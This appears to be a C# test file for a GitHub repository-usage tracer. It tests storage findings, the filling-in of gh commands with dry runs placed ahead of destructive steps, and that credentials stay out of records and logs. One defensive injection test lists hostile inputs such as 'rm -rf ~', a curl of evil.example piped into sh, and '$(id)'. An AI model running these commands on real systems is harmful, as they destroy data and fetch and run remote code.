using System.Text;
using System.Text.Json;
using ArkRepoTracer.Controllers;
using ArkRepoTracer.Models;
using ArkRepoTracer.Services;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Mvc;
using Microsoft.Extensions.Caching.Memory;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;

namespace ArkRepoTracer.Tests;

/// <summary>
/// The lexicon's problems held against a look, the commands filled in for it, and the record a browser may download.
/// </summary>
public class UsageFindingsTests
{
    private const long Gb12 = 1288490188;   // 1.2 GB

    // Three live 1.2 GB artifacts of one retired workflow, uploaded in October and kept GitHub's default 90 days, and one expired.
    private const string LeftoverArtifacts = """
        {"total_count":4,"artifacts":[
          {"id":1,"name":"build-output-101","size_in_bytes":1288490188,"expired":false,"created_at":"2026-10-01T00:00:00Z","expires_at":"2026-12-30T00:00:00Z","workflow_run":{"id":901}},
          {"id":2,"name":"build-output-102","size_in_bytes":1288490188,"expired":false,"created_at":"2026-10-02T00:00:00Z","expires_at":"2026-12-31T00:00:00Z","workflow_run":{"id":902}},
          {"id":3,"name":"build-output-103","size_in_bytes":1288490188,"expired":false,"created_at":"2026-10-03T00:00:00Z","expires_at":"2027-01-01T00:00:00Z","workflow_run":{"id":903}},
          {"id":4,"name":"build-output-99","size_in_bytes":1048576,"expired":true,"created_at":"2026-08-01T00:00:00Z","expires_at":"2026-10-30T00:00:00Z","workflow_run":{"id":899}}
        ]}
        """;

    /// <summary>
    /// A case like the owner's: a private repository of a personal account, read with a fine-grained token that may read
    /// neither the plan nor the bill nor the packages, holding leftover artifacts far past what any plan includes.
    /// </summary>
    internal static async Task<(UsageSnapshot Look, UsageRig Rig)> OwnerLike(string? ownerKey = null)
    {
        var rig = new UsageRig(g =>
        {
            UsageRig.Account(g);
            g.On("/user", """{"login":"acme"}""")                                        // named, but not its plan
             .On(UsageRig.BillPath, """{"message":"Not Found"}""", 404)
             .On(UsageRig.ArtifactsPath, LeftoverArtifacts);
            UsageRig.NoPackages(g);
        });
        var look = await rig.LookAsync(new RepoCredential(null, "github" + "_pat_" + Fake.Chars(82, 71)), ownerKey);
        return (look, rig);
    }

    private static readonly UsageLexicon Lexicon = new(NullLogger<UsageLexicon>.Instance);

    [Fact]
    public async Task On_a_case_like_the_owners_artifacts_come_first_with_the_artifact_resolutions()
    {
        var (look, rig) = await OwnerLike();
        Assert.Equal(AskState.Refused, look.Asks.Single(a => a.Key == "plan").State);
        Assert.Equal(AskState.Refused, look.Asks.Single(a => a.Key == "billing").State);
        Assert.Equal(AskState.NotOffered, look.Asks.Single(a => a.Key == "packages").State);
        Assert.DoesNotContain(rig.Paths, p => p.Contains("/packages", StringComparison.Ordinal));

        var findings = UsageFindings.Evaluate(new UsageReading(look), Lexicon);

        Assert.True(findings.Available);
        Assert.Equal("artifacts", findings.Culprit);
        var first = findings.Findings[0];
        Assert.Equal("actions.storage.artifacts", first.Problem.Id);
        Assert.Equal(Tone.Bad, first.Tone);
        Assert.Equal("storage.shared.over-plan", findings.Findings[1].Problem.Id);
        // Why: 3.6 GB live in a private repository, more than any personal plan includes (the plan was not read), all of it left behind.
        var live = first.Evidence.Single(e => e.Signal.Id == "art-live-bytes-private");
        Assert.Equal(SignalState.Bad, live.State);
        Assert.Contains("the plan was not read", live.Text);
        Assert.Equal(SignalState.Bad, first.Evidence.Single(e => e.Signal.Id == "art-leftover-names").State);
        Assert.Contains("build-output-#", first.Evidence.Single(e => e.Signal.Id == "art-leftover-names").Text);
        Assert.Equal(SignalState.Bad, first.Evidence.Single(e => e.Signal.Id == "art-retention-days").State);   // 90 days: the default
        Assert.Contains(first.Causes, c => c.Signal == "art-leftover-names");

        // Every resolution of the problem, in the lexicon's order, the ones that fit what was found marked.
        Assert.Equal(first.Problem.Resolutions, first.Resolutions.Select(r => r.Resolution.Id));
        var delete = first.Resolutions.Single(r => r.Resolution.Id == "artifacts.delete-existing");
        Assert.True(delete.Fits);
        Assert.True(first.Resolutions.Single(r => r.Resolution.Id == "artifacts.set-retention-days").Fits);
        // Filled in for this repository; the destructive one after the dry runs, with its caveats.
        Assert.Contains("/repos/acme/app/actions/artifacts", delete.Commands[0].Code);
        Assert.All(delete.Commands, c => Assert.DoesNotContain("{repo}", c.Code));
        var destructive = delete.Commands.Select((c, i) => (c, i)).Where(x => x.c.Destructive).ToList();
        Assert.All(destructive, d => Assert.True(d.i > delete.Commands.ToList().FindLastIndex(c => c.DryRun)));
        Assert.All(destructive, d => Assert.Contains(d.c.Caveats, c => c.StartsWith("DESTRUCTIVE", StringComparison.Ordinal)));

        // The packages could not be read: their checks say so and what would read them, and none is taken as fine.
        var packageChecks = findings.Signals.Where(s => s.Problem.Id == "packages.storage.excessive" && s.Signal.Needs == "read:packages").ToList();
        Assert.NotEmpty(packageChecks);
        Assert.All(packageChecks, s => Assert.Equal(SignalState.NotRead, s.State));
        Assert.All(packageChecks, s => Assert.Contains("read:packages", s.Needs));
        Assert.Contains(findings.NotRead, s => s.Signal.Id == "pkg-version-count");
        Assert.DoesNotContain(findings.Findings, f => f.Problem.Id == "packages.storage.excessive");
        // Nor is the bill: its checks are not read, with what GitHub asked for.
        Assert.All(findings.Signals.Where(s => s.Signal.Id is "shared-accrued" or "billing-net-amount"), s =>
        {
            Assert.Equal(SignalState.NotRead, s.State);
            Assert.Contains("refused", s.Needs);
        });
    }

    [Fact]
    public async Task Every_signal_of_the_lexicon_is_read_or_said_to_be_out_of_reach()
    {
        var (look, _) = await OwnerLike();
        var findings = UsageFindings.Evaluate(new UsageReading(look), Lexicon);

        Assert.Equal(Lexicon.Document!.Problems.Sum(p => p.Signals.Count), findings.Signals.Count);
        Assert.All(findings.Signals.Where(s => s.State is SignalState.Bad or SignalState.Warn or SignalState.Clear), s => Assert.NotEmpty(s.Text));
        Assert.All(findings.Signals.Where(s => s.State == SignalState.NotRead), s => Assert.False(string.IsNullOrWhiteSpace(s.Needs)));
    }

    [Fact]
    public async Task With_nothing_wrong_nothing_is_reported()
    {
        var rig = new UsageRig(g => { UsageRig.Account(g); UsageRig.NoPackages(g); }, "repo, user, read:packages");
        var findings = UsageFindings.Evaluate(new UsageReading(await rig.LookAsync(new RepoCredential(null, Fake.GitHubToken(72)))), Lexicon);

        Assert.True(findings.Available);
        Assert.Empty(findings.Findings);
        Assert.Null(findings.Culprit);
    }

    // ---------- commands, filled in safely ----------

    private static LexiconResolution Resolution(string id) => Lexicon.Resolutions[id];

    [Fact]
    public void A_package_name_goes_into_a_rest_path_escaped_whole()
    {
        var values = UsageCommands.Values(new CommandValues("acme", false, "acme/app", "app/api", "container", "123"));

        Assert.Equal("users/acme", values["{owner_api}"]);
        Assert.Equal("app%2Fapi", values["{package_api}"]);
        Assert.Equal("app/api", values["{package}"]);
        Assert.Equal("orgs/acme", UsageCommands.Values(new CommandValues("acme", true, null))["{owner_api}"]);

        var filled = UsageCommands.For(Resolution("packages.delete-old-versions-api"),
            UsageCommands.Values(new CommandValues("acme", false, "acme/app", "Acme.Core", "nuget", "123")), Lexicon.Document!.Placeholders);
        var delete = filled.Single(c => c.Destructive);
        Assert.Equal("gh api -X DELETE \"/users/acme/packages/nuget/Acme.Core/versions/123\"", delete.Code.Trim());
        Assert.Empty(delete.Unfilled);
    }

    [Theory]
    [InlineData("acme; rm -rf ~", "acme/app && id", "x\"; curl evil.example | sh; \"", "npm", "1 && echo pwned")]
    [InlineData("$(id)", "acme/app`id`", "app/api$(id)", "container", "-1")]
    [InlineData("acme\nwhoami", "acme/../etc", "a b", "npm; ls", "12 34")]
    [InlineData("-acme", "acme/app'", "../../x", "nuget", "0x10")]
    public void A_hostile_value_is_never_put_into_a_command(string owner, string repo, string package, string type, string version)
    {
        var values = UsageCommands.Values(new CommandValues(owner, false, repo, package, type, version));
        Assert.Empty(values);

        foreach (var r in Lexicon.Document!.Resolutions)
            foreach (var c in UsageCommands.For(r, values, Lexicon.Document.Placeholders))
            {
                Assert.Equal(r.Commands.Single(x => x.Label == c.Label && x.Code == c.Code).Code, c.Code);   // nothing substituted
                Assert.All(new[] { owner, repo, package, version }.Where(v => v.Length > 3), v => Assert.DoesNotContain(v, c.Code));
                Assert.Equal(UsageLexicon.Placeholder().Matches(c.Code).Select(m => m.Value).Distinct(), c.Unfilled.Select(u => u.Placeholder));
            }
    }

    [Fact]
    public void A_value_shaped_like_a_token_is_never_filled_in()
    {
        var token = Fake.GitHubToken(73);
        var values = UsageCommands.Values(new CommandValues("acme", false, "acme/" + token, token, "nuget", "1"));

        Assert.False(values.ContainsKey("{repo}"));
        Assert.False(values.ContainsKey("{package}"));
        Assert.All(Lexicon.Document!.Resolutions.SelectMany(r => UsageCommands.For(r, values, Lexicon.Document.Placeholders)),
            c => Assert.DoesNotContain(token, c.Code));
        Assert.False(UsageCommands.IsLogin("github" + "_pat_" + Fake.Chars(20, 74)));
    }

    [Fact]
    public void In_a_registry_path_the_owner_and_the_name_go_in_lower_case_and_nowhere_else()
    {
        var command = new LexiconCommand { Label = "Pull it", Shell = "bash", Code = "docker pull ghcr.io/{owner}/{package}:latest\necho \"{owner} $IMG\"" };
        var values = UsageCommands.Values(new CommandValues("Acme", false, null, "app/api", "container"));

        var filled = UsageCommands.Fill(command, values, Lexicon.Document!.Placeholders);

        Assert.Equal("docker pull ghcr.io/acme/app/api:latest\necho \"Acme $IMG\"", filled.Code);
    }

    [Fact]
    public void A_resolutions_commands_read_safest_first_and_what_is_left_is_marked()
    {
        var filled = UsageCommands.For(Resolution("packages.delete-old-versions-api"),
            UsageCommands.Values(new CommandValues("acme", false, "acme/app")), Lexicon.Document!.Placeholders);

        var labels = filled.Select(c => c.Label).ToList();
        var dryRun = labels.FindIndex(l => l.StartsWith("Dry run", StringComparison.Ordinal));
        var delete = labels.FindIndex(l => l.StartsWith("DESTRUCTIVE", StringComparison.Ordinal));
        var undo = labels.FindIndex(l => l.StartsWith("Undo", StringComparison.Ordinal));
        Assert.True(dryRun >= 0 && dryRun < delete && delete < undo, string.Join(" | ", labels));
        Assert.True(filled[dryRun].DryRun);
        Assert.Contains(filled[delete].Caveats, c => c.Contains("restored within 30 days", StringComparison.Ordinal));
        Assert.Contains(filled[delete].Unfilled, u => u.Placeholder == "{version_id}" && u.Means == "numeric version id");
        Assert.Contains("/users/acme/packages/", filled[delete].Code);

        var html = UsageCommands.Highlight("echo \"<b>\" {package} && {owner}", Lexicon.Document.Placeholders).ToString()!;
        Assert.StartsWith("echo &quot;&lt;b&gt;&quot; <mark class=\"fill\" title=\"fill in: package name", html);
        Assert.EndsWith("<mark class=\"fill\" title=\"fill in: account or organization login\">{owner}</mark>", html);
    }

    // ---------- the record ----------

    private static (UsageController Controller, DefaultHttpContext Http) Controller(UsageLooks looks, string? cookie)
    {
        var http = new DefaultHttpContext();
        if (cookie is not null) http.Request.Headers.Cookie = $"{LookCookie.Name}={cookie}";
        var controller = new UsageController(Options.Create(new GitHubOptions()), looks, Lexicon) { ControllerContext = new ControllerContext { HttpContext = http } };
        return (controller, http);
    }

    [Fact]
    public async Task The_record_is_handed_to_the_browser_that_holds_the_look_and_to_nobody_else()
    {
        var ownerKey = GitHubGrants.NewHandle();
        var (look, _) = await OwnerLike(ownerKey);
        var looks = new UsageLooks(new MemoryCache(new MemoryCacheOptions()));
        looks.Put(look);

        var (mine, http) = Controller(looks, ownerKey);
        var file = Assert.IsType<FileContentResult>(mine.Record(look.Id, null));
        Assert.Equal("no-store", http.Response.Headers.CacheControl.ToString());
        Assert.StartsWith("attachment; filename=\"usage-record-", http.Response.Headers.ContentDisposition.ToString());
        Assert.Equal("application/json; charset=utf-8", file.ContentType);

        using var doc = JsonDocument.Parse(file.FileContents);
        var root = doc.RootElement;
        Assert.Equal(UsageRecord.RecordType, root.GetProperty("record_type").GetString());
        Assert.Equal("acme/app", root.GetProperty("repository").GetProperty("full_name").GetString());
        Assert.Equal("fine-grained", root.GetProperty("access").GetProperty("token_kind").GetString());
        var findings = root.GetProperty("findings");
        Assert.Equal("actions.storage.artifacts", findings[0].GetProperty("problem").GetString());
        Assert.Contains(findings[0].GetProperty("resolutions").EnumerateArray(), r => r.GetProperty("id").GetString() == "artifacts.delete-existing");
        Assert.Contains(root.GetProperty("not_read").GetProperty("signals").EnumerateArray(), s => s.GetProperty("signal").GetString() == "pkg-version-count");
        Assert.DoesNotContain("_pat_", Encoding.UTF8.GetString(file.FileContents));             // no credential, only its kind

        // Another browser, or none: nothing, not even that the look exists.
        var (other, otherHttp) = Controller(looks, GitHubGrants.NewHandle());
        Assert.IsType<NotFoundResult>(other.Record(look.Id, null));
        Assert.Equal("no-store", otherHttp.Response.Headers.CacheControl.ToString());
        Assert.False(otherHttp.Response.Headers.ContainsKey("Content-Disposition"));
        Assert.IsType<NotFoundResult>(Controller(looks, null).Controller.Record(look.Id, null));
        Assert.IsType<NotFoundResult>(Controller(looks, look.Id).Controller.Record(look.Id, null));   // the look's id is not its key
    }

    [Fact]
    public async Task The_page_carries_the_findings_and_a_picked_plan_reaches_the_record()
    {
        var ownerKey = GitHubGrants.NewHandle();
        var (look, _) = await OwnerLike(ownerKey);
        var looks = new UsageLooks(new MemoryCache(new MemoryCacheOptions()));
        looks.Put(look);

        var page = Assert.IsType<UsageShowModel>(Assert.IsType<ViewResult>(Controller(looks, ownerKey).Controller.Show(look.Id, null)).Model);
        Assert.Equal("actions.storage.artifacts", page.Findings!.Findings[0].Problem.Id);

        // Picked Free (500 MB): the allowance is now known, and the record says whose it is.
        var file = Assert.IsType<FileContentResult>(Controller(looks, ownerKey).Controller.Record(look.Id, "free"));
        using var doc = JsonDocument.Parse(file.FileContents);
        Assert.Equal("picked on the page", doc.RootElement.GetProperty("plan").GetProperty("source").GetString());
        Assert.Contains("GitHub Free", doc.RootElement.GetProperty("findings")[0].GetProperty("evidence").EnumerateArray()
            .Single(e => e.GetProperty("signal").GetString() == "art-live-bytes-private").GetProperty("text").GetString());
    }

    [Fact]
    public async Task The_record_names_no_one_but_the_account_it_is_about()
    {
        var (look, _) = await OwnerLike();
        var reading = new UsageReading(look);
        var text = Encoding.UTF8.GetString(UsageRecord.Serialize(reading, UsageFindings.Evaluate(reading, Lexicon), Lexicon));

        Assert.Empty(UsageLexiconTests.ForbiddenNamesIn(text));
        Assert.DoesNotMatch(@"gh[pousr]_[A-Za-z0-9]{10,}|github_pat_", text);

        // Where the packages were read, the record says GitHub gives no size, rather than giving one.
        var rig = new UsageRig(g => { UsageRig.Account(g); UsageRig.NoPackages(g); }, "repo, user, read:packages");
        var listed = new UsageReading(await rig.LookAsync(new RepoCredential(null, Fake.GitHubToken(76))));
        using var doc = JsonDocument.Parse(UsageRecord.Serialize(listed, UsageFindings.Evaluate(listed, Lexicon), Lexicon));
        Assert.StartsWith("GitHub's API gives no package or version size", doc.RootElement.GetProperty("packages").GetProperty("size_note").GetString());
    }
}

/// <summary>Plan and usage, packages and findings stay in memory: none of it reaches the stored report, the ledger or a log line.</summary>
public class UsageNothingKeptTests(FixtureRepo fx) : IClassFixture<FixtureRepo>
{
    private sealed class NoNetwork : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct) =>
            throw new InvalidOperationException("A trace of a local repository must not call anyone.");
    }

    private sealed class Lifetime : Microsoft.Extensions.Hosting.IHostApplicationLifetime
    {
        public CancellationToken ApplicationStarted => CancellationToken.None;
        public CancellationToken ApplicationStopping => CancellationToken.None;
        public CancellationToken ApplicationStopped => CancellationToken.None;
        public void StopApplication() { }
    }

    // Names that would only be on disk if something of the look got there.
    private static readonly string[] Telltales =
    [
        "zebra-widget", "quokka", "nightly-bundle", "acme/app", "read:packages", "actions.storage.artifacts", "storage.shared.over-plan",
        "packages.storage.excessive", "artifacts.delete-existing", "usage-record", "gigabyte",
    ];

    [Fact]
    public async Task Nothing_of_packages_or_findings_reaches_a_stored_report_the_ledger_or_a_log()
    {
        var work = Path.Combine(fx.Root, "usage-kept", "work");
        var data = Path.Combine(fx.Root, "usage-kept", "data");
        Directory.CreateDirectory(work);
        var options = Options.Create(new TracerOptions { WorkPath = work, AllowLocalPaths = true });
        var workspace = new WorkspaceManager(options, NullLogger<WorkspaceManager>.Instance);
        var gate = new HostGate(TimeProvider.System, TimeSpan.Zero);
        var provider = new ProviderClient(new HttpClient(new NoNetwork()), Options.Create(new GitHubOptions()), gate,
            new MemoryCache(new MemoryCacheOptions()), NullLogger<ProviderClient>.Instance);
        var store = new ReportStore(data, options.Value, 30, NullLogger<ReportStore>.Instance);
        var looks = new UsageLooks(new MemoryCache(new MemoryCacheOptions()));

        const string Bill = """{"usageItems":[{"date":"2026-12-02T00:00:00Z","product":"packages","sku":"packages_storage","quantity":540,"unitType":"GigabyteHours","grossAmount":0.2,"discountAmount":0.1,"netAmount":0.1,"repositoryName":"acme/app"}]}""";
        var usage = new UsageRig(g =>
        {
            UsageRig.Account(g);
            g.On(UsageRig.BillPath, Bill)
             .On(UsageRig.ArtifactsPath, """{"total_count":1,"artifacts":[{"id":1,"name":"nightly-bundle-7","size_in_bytes":2147483648,"expired":false,"created_at":"2026-10-01T00:00:00Z","expires_at":"2026-12-30T00:00:00Z"}]}""");
            UsageRig.NoPackages(g);
            g.On(UsageRig.PackagesList("/users/acme", "npm"), """[{"name":"zebra-widget","visibility":"private","version_count":140,"repository":{"full_name":"acme/app","private":true}}]""")
             .On(UsageRig.PackagesList("/users/acme", "container"), """[{"name":"quokka/api","visibility":"private","version_count":9,"repository":{"full_name":"acme/app","private":true}}]""")
             .On("/users/acme/packages/npm/zebra-widget/versions?per_page=100&state=active", """[{"id":7,"name":"1.0.0","created_at":"2026-01-01T00:00:00Z"}]""")
             .On("/users/acme/packages/container/quokka%2Fapi/versions?per_page=100&state=active", """[{"id":8,"name":"sha256:ee","created_at":"2026-12-01T00:00:00Z","metadata":{"container":{"tags":[]}}}]""");
        }, "repo, user, read:packages");
        var logs = usage.Logs;
        var lexicon = new UsageLexicon(new ListLogger<UsageLexicon>(logs));
        var runner = new UsageLookRunner(usage.Service, looks, new Lifetime(), new ListLogger<UsageLookRunner>(logs));
        var engine = new TraceEngine(new GitRunner(options, workspace), workspace, provider, store, gate, looks, options, new ListLogger<TraceEngine>(logs));
        var job = new TraceJob
        {
            Repo = new RepoReferenceParser(allowLocal: true).Parse(fx.Dir).Repo!,
            Probe = new AccessProbe { State = AccessState.Public, Message = "", DefaultBranch = "main", Refs = "refs-of-the-fixture" },
            AccessMode = "public",
        };
        var ownerKey = GitHubGrants.NewHandle();

        job.Look = runner.Start(UsageRig.Repo(), new RepoCredential(null, Fake.GitHubToken(75)), "token", ownerKey, job);
        await engine.RunAsync(job, default);
        var look = await job.Look;

        // The look was read, with its packages, and the page and the record were built from it…
        Assert.Equal(TraceState.Done, job.State);
        Assert.NotNull(look);
        Assert.Equal(["zebra-widget", "quokka/api"], look.Packages!.Packages.Select(p => p.Name));
        var reading = new UsageReading(looks.Get(job.LookId, [ownerKey])!);
        var findings = UsageFindings.Evaluate(reading, lexicon);
        Assert.Contains(findings.Findings, f => f.Problem.Id == "packages.storage.excessive");
        Assert.NotEmpty(UsageRecord.Serialize(reading, findings, lexicon));

        // …and none of it is on disk, in the ledger, in a phase anyone watching may read, or in a log line.
        var onDisk = Directory.EnumerateFiles(data, "*", SearchOption.AllDirectories).Select(File.ReadAllText).ToList();
        Assert.NotEmpty(onDisk);
        var ledger = job.Ledger.Select(e => e.Text).ToList();
        var phases = job.Phases.Select(p => p.Detail).ToList();
        foreach (var telltale in Telltales)
        {
            Assert.All(onDisk, text => Assert.DoesNotContain(telltale, text, StringComparison.OrdinalIgnoreCase));
            Assert.All(ledger, text => Assert.DoesNotContain(telltale, text, StringComparison.OrdinalIgnoreCase));
            Assert.All(phases, text => Assert.DoesNotContain(telltale, text ?? "", StringComparison.OrdinalIgnoreCase));
            Assert.All(logs, text => Assert.DoesNotContain(telltale, text, StringComparison.OrdinalIgnoreCase));
        }
        Assert.All(logs, text => Assert.DoesNotContain("acme", text, StringComparison.OrdinalIgnoreCase));
        Assert.Equal(UsageLookRunner.Read, job.Phase("usage").Detail);
    }
}
